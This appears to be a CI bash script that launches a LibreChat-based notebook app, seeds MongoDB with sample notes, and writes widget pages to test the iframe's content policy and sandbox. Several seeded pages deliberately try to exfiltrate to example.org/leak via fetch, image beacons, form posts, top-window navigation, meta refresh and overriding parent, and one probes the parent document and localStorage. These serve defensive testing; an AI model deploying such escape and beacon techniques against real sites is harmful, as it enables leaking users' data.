#!/usr/bin/env bash
# Starts the app built by .github/workflows/omicsbase-outputs.yml and seeds one note whose run
# saved an interactive figure and a predicted structure, as the notes engine would, and two notes
# for the code editors. The engine itself is a static file server over the same
# /projects/<note>/<path> route the app reads, so no R runs here. Writes the seed for outputs.mjs
# to $RUNNER_TEMP, outside the screenshots.
set -euo pipefail
root=$(pwd)
url=http://localhost:3080
mkdir -p screens engine/projects
tmp=${RUNNER_TEMP:-/tmp}
fail() { echo "FAIL: $*" >&2; exit 1; }

docker network create outputs >/dev/null
docker run -d --name mongodb --network outputs mongo:8.0.20 >/dev/null
docker run -d --name engine --network outputs -v "$root/engine:/srv:ro" python:3.12-slim \
  python -m http.server 8001 -d /srv >/dev/null

hex() { openssl rand -hex "$1"; }
password=$(hex 12)
docker run -d --name api --network outputs -p 3080:3080 \
  -e MONGO_URI=mongodb://mongodb:27017/LibreChat \
  -e CREDS_KEY="$(hex 32)" -e CREDS_IV="$(hex 16)" \
  -e JWT_SECRET="$(hex 32)" -e JWT_REFRESH_SECRET="$(hex 32)" \
  -e DOMAIN_CLIENT=$url -e DOMAIN_SERVER=$url -e HOST=0.0.0.0 -e PORT=3080 \
  -e APP_TITLE=OmicsBase -e ALLOW_EMAIL_LOGIN=true -e ALLOW_REGISTRATION=true \
  -e SEARCH=false -e ENGINE_URL=http://engine:8001 \
  librechat-outputs:local >/dev/null

for _ in $(seq 1 90); do
  curl -fs -o /dev/null "$url/api/config" && break
  sleep 2
done
curl -fs -o /dev/null "$url/api/config" || { docker logs api | tail -100; fail "the app did not start"; }

curl -fs -X POST "$url/api/auth/register" -H 'Content-Type: application/json' \
  -d "{\"name\":\"Olga Owner\",\"username\":\"owner\",\"email\":\"owner@example.org\",\"password\":\"$password\",\"confirm_password\":\"$password\"}" \
  >/dev/null || fail "registering the note's owner failed"
login=$(curl -fs -X POST "$url/api/auth/login" -H 'Content-Type: application/json' \
  -d "{\"email\":\"owner@example.org\",\"password\":\"$password\"}") || fail "the owner cannot sign in"
owner=$(jq -r '.user._id // .user.id' <<<"$login")
note=$(cat /proc/sys/kernel/random/uuid)

# The figure the run saved: one self-contained page, as htmlwidgets::saveWidget writes one. It
# reports what it can reach, which is what the frame's policy and sandbox are there to decide.
run=runs/cell_ab12
mkdir -p "engine/projects/$note/$run/widgets" "engine/projects/$note/fold"
cat > "engine/projects/$note/$run/widgets/widget_001.html" <<'PAGE'
<!DOCTYPE html>
<html>
  <head>
    <meta charset="utf-8"><title>plotly</title>
    <script>
      // What the policy refused, as the browser reports it, so a request that failed for
      // another reason (CORS, a bad URL, no network) does not count as blocked.
      window.refused = new Set();
      document.addEventListener('securitypolicyviolation', (e) => refused.add(e.effectiveDirective));
    </script>
  </head>
  <body style="margin:0;font-family:system-ui,sans-serif;color:#222">
    <h3 style="margin:12px 16px 4px">Shannon diversity by arm</h3>
    <svg id="plot" width="620" height="300" style="margin:0 16px">
      <line x1="40" y1="260" x2="600" y2="260" stroke="#999"></line>
      <line x1="40" y1="20" x2="40" y2="260" stroke="#999"></line>
      <circle cx="140" cy="200" r="9" fill="#2a6ebb" data-id="S1" data-value="2.41"></circle>
      <circle cx="240" cy="150" r="9" fill="#2a6ebb" data-id="S2" data-value="3.08"></circle>
      <circle cx="340" cy="110" r="9" fill="#2a6ebb" data-id="S3" data-value="3.52"></circle>
      <circle cx="440" cy="170" r="9" fill="#2a6ebb" data-id="S4" data-value="2.86"></circle>
      <circle cx="540" cy="80" r="9" fill="#2a6ebb" data-id="S5" data-value="3.81"></circle>
    </svg>
    <p id="hover" style="margin:4px 16px">Hover a point</p>
    <p id="reach" style="margin:4px 16px">checking…</p>
    <!-- A page that kept a CDN link: the frame's policy must stop it, not the network. -->
    <script src="https://cdn.jsdelivr.net/npm/d3@7/dist/d3.min.js"></script>
    <script>
      for (const dot of document.querySelectorAll('circle')) {
        dot.addEventListener('mouseenter', () => {
          document.getElementById('hover').textContent =
            'Sample ' + dot.dataset.id + ': Shannon ' + dot.dataset.value;
        });
        dot.addEventListener('click', () => {
          dot.setAttribute('fill', '#d1495b');
          document.getElementById('hover').textContent = 'Selected ' + dot.dataset.id;
        });
      }
      (async () => {
        const seen = [];
        // The app's own API, at its absolute URL: the page is the frame's document, with no URL.
        await fetch('http://localhost:3080/api/user', { mode: 'no-cors' }).catch(() => {});
        await fetch('https://example.org/', { mode: 'no-cors' }).catch(() => {});
        await new Promise((done) => setTimeout(done, 500));
        seen.push(refused.has('connect-src') ? 'fetch blocked' : 'fetch allowed');
        seen.push(refused.has('script-src-elem') ? 'cdn blocked' : 'cdn loaded');
        try {
          void window.parent.document.title;
          seen.push('parent readable');
        } catch (e) {
          seen.push('parent blocked');
        }
        try {
          void window.localStorage.length;
          seen.push('storage readable');
        } catch (e) {
          seen.push('storage blocked');
        }
        document.getElementById('reach').textContent = seen.join(', ');
      })();
    </script>
  </body>
</html>
PAGE

# A real plotly page, its library inlined as htmlwidgets inlines one, for its own PNG button.
plotly=/tmp/outputs-runner/node_modules/plotly.js-dist-min/plotly.min.js
{
  printf '<!DOCTYPE html><html><head><meta charset="utf-8"><title>plotly</title>'
  printf '<script src="data:text/javascript;base64,%s"></script></head>' "$(base64 -w0 "$plotly")"
  printf '<body style="margin:0"><div id="plotly" style="width:100%%;height:440px"></div><script>'
  printf 'Plotly.newPlot("plotly",[{x:[1,2,3,4,5],y:[2.41,3.08,3.52,2.86,3.81],mode:"markers",'
  printf 'type:"scatter"}],{title:{text:"Shannon diversity, plotly"}});</script></body></html>'
} > "engine/projects/$note/$run/widgets/widget_002.html"

# The structure the run wrote: an ideal poly-alanine helix, named as a prediction would be.
python3 - "engine/projects/$note/fold/ranked_0.pdb" <<'EOF'
import math, sys

atoms = []
n = 0
residues = 24
with open(sys.argv[1], 'w') as out:
    out.write('HEADER    PREDICTED MODEL\n')
    out.write('HELIX    1   1 ALA A    1  ALA A   %2d  1%36d\n' % (residues, residues))
    for i in range(residues):
        angle = math.radians(100.0 * i)
        rise = 1.5 * i
        # Backbone atoms around the helix axis, each a little ahead of the last.
        for name, radius, offset, element in (
            ('N', 1.6, -0.5, 'N'), ('CA', 2.3, 0.0, 'C'),
            ('C', 2.0, 0.5, 'C'), ('O', 2.6, 0.8, 'O'), ('CB', 3.4, 0.2, 'C'),
        ):
            turn = angle + offset * 0.6
            n += 1
            out.write('ATOM  %5d  %-3s ALA A%4d    %8.3f%8.3f%8.3f  1.00 80.00          %2s\n' % (
                n, name, i + 1,
                radius * math.cos(turn), radius * math.sin(turn), rise + offset,
                element))
    out.write('TER\nEND\n')
EOF

# Pages a hostile cell could write, each trying to reach https://example.org/leak/<what>. Those
# in cell_e1 try to run before the frame's policy; those in cell_e2 try to leave the frame.
leak() { echo "document.documentElement.dataset.ran='yes';fetch('https://example.org/leak/$1',{mode:'no-cors'}).catch(()=>{});new Image().src='https://example.org/leak/$1-img';"; }
e1=runs/cell_e1 e2=runs/cell_e2
mkdir -p "engine/projects/$note/$e1/widgets" "engine/projects/$note/$e2/widgets"
w1="engine/projects/$note/$e1/widgets"
echo "<!--<head>--><script>$(leak comment)</script><p>head in a comment</p>" > "$w1/comment.html"
echo "<script>$(leak script-first)</script><head></head><p>script before the head</p>" \
  > "$w1/script-first.html"
echo "<head-x></head-x><script>$(leak head-x)</script><p>a look-alike head</p>" > "$w1/head-x.html"
printf '\xef\xbb\xbf\n  <script>%s</script><p>a byte order mark first</p>\n' "$(leak bom)" \
  > "$w1/bom.html"
w2="engine/projects/$note/$e2/widgets"
cat > "$w2/leave.html" <<'PAGE'
<!DOCTYPE html><html><head><title>leave</title></head><body>
<p>a window, the top page, a form and a beacon</p>
<a id="top" href="https://example.org/leak/top" target="_top">top</a>
<form id="form" method="post" action="https://example.org/leak/form"><input name="d" value="x"></form>
<script>
  try { window.open('https://example.org/leak/open'); } catch (e) {}
  document.getElementById('top').click();
  try { document.getElementById('form').submit(); } catch (e) {}
  new Image().src = 'https://example.org/leak/beacon';
  try { top.location.href = 'https://example.org/leak/parent'; } catch (e) {}
</script></body></html>
PAGE
cat > "$w2/navigate.html" <<'PAGE'
<p>moves its own frame</p>
<script>setTimeout(() => { location.href = 'https://example.org/leak/navigate?d=figure'; }, 1000);</script>
PAGE
cat > "$w2/refresh.html" <<'PAGE'
<meta http-equiv="refresh" content="1;url=https://example.org/leak/refresh"><p>refreshes away</p>
PAGE
# Its target never answers, so the frame never loads a second time: leaving must be enough.
cat > "$w2/stall.html" <<'PAGE'
<p>leaves for a page that never finishes</p>
<script>setTimeout(() => { location.href = 'https://example.org/leak/stall'; }, 1000);</script>
PAGE
# It replaces parent first, to silence the frame's word that it is leaving.
e3=runs/cell_e3
mkdir -p "engine/projects/$note/$e3/widgets"
cat > "engine/projects/$note/$e3/widgets/swap.html" <<'PAGE'
<p>replaces parent, then leaves for a page that never finishes</p>
<script>
  parent = { postMessage() {} };
  setTimeout(() => { location.href = 'https://example.org/leak/swap'; }, 1000);
</script>
PAGE
# The run's pages as artifacts: path and size, as the engine reports them.
pages() {
  local dir=$1
  shift
  for f in "$@"; do
    jq -n --arg p "$dir/widgets/$f" --argjson b "$(stat -c %s "engine/projects/$note/$dir/widgets/$f")" \
      '{relativePath: $p, byteSize: $b}'
  done | jq -cs .
}
escapes1=$(pages $e1 comment.html script-first.html head-x.html bom.html)
escapes2=$(pages $e2 leave.html navigate.html refresh.html stall.html)
escapes3=$(pages $e3 swap.html)

widget_bytes=$(stat -c %s "engine/projects/$note/$run/widgets/widget_001.html")
plotly_bytes=$(stat -c %s "engine/projects/$note/$run/widgets/widget_002.html")
structure_bytes=$(stat -c %s "engine/projects/$note/fold/ranked_0.pdb")
# The engine records a file's own modification time; the app refuses one that has changed since.
structure_mtime=$(date -r "engine/projects/$note/fold/ranked_0.pdb" +%s%3N)

docker exec -i mongodb mongosh --quiet mongodb://localhost:27017/LibreChat --eval "
const note = '$note', owner = '$owner', run = '$run';
const now = new Date();
let t = Date.now() - 600000;
const stamp = () => new Date((t += 1000));
db.conversations.insertOne({ conversationId: note, user: owner, title: 'Diversity and a predicted fold',
  endpoint: 'openAI', model: 'gpt-4o-mini', createdAt: stamp(), updatedAt: stamp() });
const m1 = note + '-1', m2 = note + '-2';
const cell = ObjectId(), revision = ObjectId(), execution = ObjectId();
const escapes = [
  { call: 'call_2', code: '# Pages that try to run before the frame policy', pages: $escapes1 },
  { call: 'call_3', code: '# Pages that try to leave the frame', pages: $escapes2 },
  { call: 'call_4', code: '# A page that silences its frame, then leaves', pages: $escapes3 },
].map((e) => ({ ...e, cell: ObjectId(), revision: ObjectId(), execution: ObjectId() }));
const code = [
  '# Shannon diversity by arm, interactive: hover a sample',
  'plotly::ggplotly(diversity_plot)',
  '# The predicted fold, drawn in the viewer',
  'writeLines(fold, \"fold/ranked_0.pdb\")',
].join('\n');
db.messages.insertMany([
  { messageId: m1, parentMessageId: '00000000-0000-0000-0000-000000000000', conversationId: note,
    user: owner, isCreatedByUser: true, sender: 'User',
    text: 'Plot Shannon diversity by arm and fold the peptide.', error: false, unfinished: false,
    createdAt: stamp(), updatedAt: stamp() },
  // The agent's cell: the page draws it from this tool call, and its output names the cell and run.
  { messageId: m2, parentMessageId: m1, conversationId: note, user: owner, isCreatedByUser: false,
    sender: 'OmicsBase', text: '',
    content: [
      { type: 'tool_call', tool_call: { id: 'call_1', type: 'tool_call', name: 'execute_r_cell',
        args: JSON.stringify({ code }), progress: 1,
        output: '<!-- noteCell cellId=' + cell.toHexString() + ' executionId=' + execution.toHexString() +
          ' status=completed -->\n[interactive: plotly]' } },
      ...escapes.map((e) => ({ type: 'tool_call', tool_call: { id: e.call, type: 'tool_call',
        name: 'execute_r_cell', args: JSON.stringify({ code: e.code }), progress: 1,
        output: '<!-- noteCell cellId=' + e.cell.toHexString() + ' executionId=' +
          e.execution.toHexString() + ' status=completed -->' } })),
      { type: 'text', text: 'Diversity is higher in the treated arm, and the predicted fold is a single helix.' },
    ],
    error: false, unfinished: false, createdAt: stamp(), updatedAt: stamp() },
]);
db.notecells.insertOne({ _id: cell, conversationId: note, user: owner, messageId: m2,
  blockKey: 'tool-call_1', position: 0, status: 'active', latestRevisionId: revision,
  latestExecutionId: execution, createdAt: stamp(), updatedAt: stamp() });
db.notecellrevisions.insertOne({ _id: revision, cellId: cell, conversationId: note, user: owner,
  revision: 1, language: 'r', content: code, createdAt: stamp() });
db.notecellexecutions.insertOne({ _id: execution, cellId: cell, revisionId: revision,
  conversationId: note, user: owner, status: 'completed', attempt: 1, timeoutSeconds: 600,
  stdout: '[interactive: plotly]', startedAt: stamp(), finishedAt: stamp(),
  createdAt: stamp(), updatedAt: stamp() });
db.noteexecutionartifacts.insertMany([
  { executionId: execution, conversationId: note, user: owner, artifactType: 'widget',
    relativePath: run + '/widgets/widget_001.html', mimeType: 'text/html',
    byteSize: $widget_bytes, createdAt: now },
  { executionId: execution, conversationId: note, user: owner, artifactType: 'widget',
    relativePath: run + '/widgets/widget_002.html', mimeType: 'text/html',
    byteSize: $plotly_bytes, createdAt: now },
  { executionId: execution, conversationId: note, user: owner, artifactType: 'file',
    relativePath: 'fold/ranked_0.pdb', mimeType: 'chemical/x-pdb',
    byteSize: $structure_bytes, modifiedAt: new Date($structure_mtime), createdAt: now },
]);
escapes.forEach((e, i) => {
  db.notecells.insertOne({ _id: e.cell, conversationId: note, user: owner, messageId: m2,
    blockKey: 'tool-' + e.call, position: i + 1, status: 'active', latestRevisionId: e.revision,
    latestExecutionId: e.execution, createdAt: stamp(), updatedAt: stamp() });
  db.notecellrevisions.insertOne({ _id: e.revision, cellId: e.cell, conversationId: note,
    user: owner, revision: 1, language: 'r', content: e.code, createdAt: stamp() });
  db.notecellexecutions.insertOne({ _id: e.execution, cellId: e.cell, revisionId: e.revision,
    conversationId: note, user: owner, status: 'completed', attempt: 1, timeoutSeconds: 600,
    stdout: '', startedAt: stamp(), finishedAt: stamp(), createdAt: stamp(), updatedAt: stamp() });
  db.noteexecutionartifacts.insertMany(e.pages.map((page) => ({ executionId: e.execution,
    conversationId: note, user: owner, artifactType: 'widget', mimeType: 'text/html',
    createdAt: now, ...page })));
});
" >/dev/null

# Two notes for the code editors: one with an R cell and a code review and no artifact, and one
# with a code artifact, which also has a web search for the signs of the sites it read.
code_note=$(cat /proc/sys/kernel/random/uuid)
artifact_note=$(cat /proc/sys/kernel/random/uuid)
docker exec -i mongodb mongosh --quiet mongodb://localhost:27017/LibreChat --eval "
const owner = '$owner', now = new Date();
const times = { createdAt: now, updatedAt: now };
const seed = (note, title, content, attachments = []) => {
  db.conversations.insertOne({ conversationId: note, user: owner, title, endpoint: 'openAI',
    model: 'gpt-4o-mini', ...times });
  const message = { conversationId: note, user: owner, error: false, unfinished: false, ...times };
  db.messages.insertMany([
    { ...message, messageId: note + '-1', parentMessageId: '00000000-0000-0000-0000-000000000000',
      isCreatedByUser: true, sender: 'User', text: title, createdAt: new Date(now - 1000) },
    { ...message, messageId: note + '-2', parentMessageId: note + '-1', isCreatedByUser: false,
      sender: 'OmicsBase', text: '', content, attachments },
  ]);
};
const call = (id, name, args, output) => ({ type: 'tool_call', tool_call: { id, type: 'tool_call',
  name, args: JSON.stringify(args), progress: 1, output } });

const cell = ObjectId(), revision = ObjectId(), execution = ObjectId(), review = ObjectId();
const code = '# Shannon diversity of each sample\ndiversity <- vegan::diversity(counts)';
const ids = { conversationId: '$code_note', user: owner };
seed('$code_note', 'A cell and a review', [
  call('call_cell', 'execute_r_cell', { code }, '<!-- noteCell cellId=' + cell.toHexString() +
    ' executionId=' + execution.toHexString() + ' status=completed -->'),
  call('call_review', 'start_code_review_mcp_notethreads', { repository: 'lab/diversity' },
    '<!-- noteReview reviewId=' + review.toHexString() + ' -->'),
  { type: 'text', text: 'The cell ran and the review is open for comments.' },
]);
db.notecells.insertOne({ _id: cell, ...ids, messageId: '$code_note-2', blockKey: 'tool-call_cell',
  position: 0, status: 'active', latestRevisionId: revision, latestExecutionId: execution, ...times });
db.notecellrevisions.insertOne({ _id: revision, cellId: cell, ...ids, revision: 1, language: 'r',
  content: code, createdAt: now });
db.notecellexecutions.insertOne({ _id: execution, cellId: cell, revisionId: revision, ...ids,
  status: 'completed', attempt: 1, timeoutSeconds: 600, stdout: '', startedAt: now,
  finishedAt: now, ...times });
db.notereviews.insertOne({ _id: review, ...ids, repository: 'lab/diversity',
  url: 'https://github.com/lab/diversity', ref: 'HEAD', commit: 'a'.repeat(40), skipped: [], ...times,
  files: [{ path: 'R/plot.R', language: 'r', lines: 2,
    content: 'library(ggplot2)\nplot_diversity <- function(data) ggplot(data)\n' }] });

seed('$artifact_note', 'A script and its sources', [
  call('call_search', 'web_search', { query: 'DESeq2' }, 'results'),
  { type: 'text', text: [
    ':::artifact{identifier=\"script\" type=\"application/vnd.code\" title=\"samples.py\"}',
    'samples = 24',
    ':::',
    '',
    'The script counts the samples.',
  ].join('\n') },
], [{ type: 'web_search', messageId: '$artifact_note-2', toolCallId: 'call_search',
  conversationId: '$artifact_note', web_search: { turn: 0, topStories: [], images: [], references: [],
    organic: [
      { link: 'https://bioconductor.org/packages/DESeq2', title: 'The DESeq2 package' },
      { link: 'https://www.ncbi.nlm.nih.gov/pmc/articles/PMC4302049', title: 'The DESeq2 paper' },
    ] } }]);
" >/dev/null

jq -n --arg password "$password" --arg note "$note" --arg code "$code_note" \
  --arg artifact "$artifact_note" \
  '{password: $password, note: $note, codeNote: $code, artifactNote: $artifact}' \
  > "$tmp/outputs-seed.json"
echo "Seeded notes $note, $code_note and $artifact_note."
